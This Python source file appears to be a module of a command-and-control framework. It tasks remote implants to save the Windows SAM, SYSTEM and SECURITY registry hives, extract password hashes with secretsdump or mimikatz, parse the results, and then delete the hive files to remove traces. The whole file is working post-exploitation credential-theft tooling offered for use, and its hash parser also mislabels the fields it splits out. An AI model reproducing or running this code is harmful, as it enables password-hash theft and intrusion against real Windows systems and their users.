"""
SAM Dumper — Extract SAM registry hives for hash dumping
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class SAMDumper:
    """
    SAM registry hive dumper
    
    Methods:
    - Export SAM, SYSTEM, SECURITY hives
    - Extract hashes from saved hives
    - Use secretsdump for extraction
    """
    
    @staticmethod
    def dump_hives(implant_id: str) -> Dict[str, Optional[int]]:
        """
        Dump SAM, SYSTEM, and SECURITY hives
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Dictionary of task IDs
        """
        tasks = {}
        tasks["sam"] = manager.add_task(implant_id, "reg save HKLM\\SAM sam.save")
        tasks["system"] = manager.add_task(implant_id, "reg save HKLM\\SYSTEM system.save")
        tasks["security"] = manager.add_task(implant_id, "reg save HKLM\\SECURITY security.save")
        return tasks
    
    @staticmethod
    def check_hives(implant_id: str) -> Dict[str, bool]:
        """
        Check if hives exist on beacon
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Dictionary of existence status
        """
        result = {}
        for hive in ["sam.save", "system.save", "security.save"]:
            task_id = manager.add_task(implant_id, f"dir {hive}")
            exists = False
            if task_id:
                time.sleep(1)
                query_result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                if query_result and query_result[0][0]:
                    exists = hive in query_result[0][0]
            result[hive] = exists
        return result
    
    @staticmethod
    def extract_hashes(implant_id: str, tool: str = "secretsdump") -> Optional[int]:
        """
        Extract hashes from saved hives
        
        Args:
            implant_id: Beacon ID
            tool: Tool to use (secretsdump, mimikatz)
            
        Returns:
            Task ID or None
        """
        if tool == "secretsdump":
            return manager.add_task(
                implant_id,
                "secretsdump.py -sam sam.save -system system.save -security security.save LOCAL"
            )
        elif tool == "mimikatz":
            return manager.add_task(
                implant_id,
                "mimikatz.exe sekurlsa::sam exit"
            )
        else:
            return None
    
    @staticmethod
    def extract_hashes_offline(sam_path: str, system_path: str) -> List[Dict[str, str]]:
        """
        Extract hashes from local files offline
        
        Args:
            sam_path: Path to SAM file
            system_path: Path to SYSTEM file
            
        Returns:
            List of extracted hashes
        """
        # This would use impacket or similar for offline extraction
        # Placeholder implementation
        hashes = []
        
        # In production, use: secretsdump.py -sam <sam_path> -system <system_path> LOCAL
        try:
            import subprocess
            result = subprocess.run(
                ["secretsdump.py", "-sam", sam_path, "-system", system_path, "LOCAL"],
                capture_output=True, text=True
            )
            if result.returncode == 0:
                lines = result.stdout.split('\n')
                for line in lines:
                    if ":" in line and ":::" in line:
                        parts = line.split(":::")
                        if len(parts) >= 3:
                            hashes.append({
                                "username": parts[0],
                                "rid": parts[1],
                                "hash": parts[2] if len(parts) > 2 else ""
                            })
        except Exception:
            pass
        
        return hashes
    
    @staticmethod
    def clean_hives(implant_id: str) -> Dict[str, Optional[int]]:
        """
        Remove hive files
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Dictionary of task IDs
        """
        tasks = {}
        tasks["sam"] = manager.add_task(implant_id, "del sam.save")
        tasks["system"] = manager.add_task(implant_id, "del system.save")
        tasks["security"] = manager.add_task(implant_id, "del security.save")
        return tasks
    
    @staticmethod
    def dump_and_extract(implant_id: str) -> Dict[str, Any]:
        """
        Complete SAM dump and extract workflow
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Workflow results
        """
        results = {}
        
        # Dump hives
        results["dump"] = SAMDumper.dump_hives(implant_id)
        time.sleep(2)
        
        # Check hives
        results["check"] = SAMDumper.check_hives(implant_id)
        
        # Extract hashes
        if all(results["check"].values()):
            results["extract"] = SAMDumper.extract_hashes(implant_id)
            time.sleep(3)
            if results["extract"]:
                task_result = db.query("SELECT result FROM tasks WHERE id=?", (results["extract"],))
                if task_result and task_result[0][0]:
                    results["hashes"] = task_result[0][0]
        
        return results
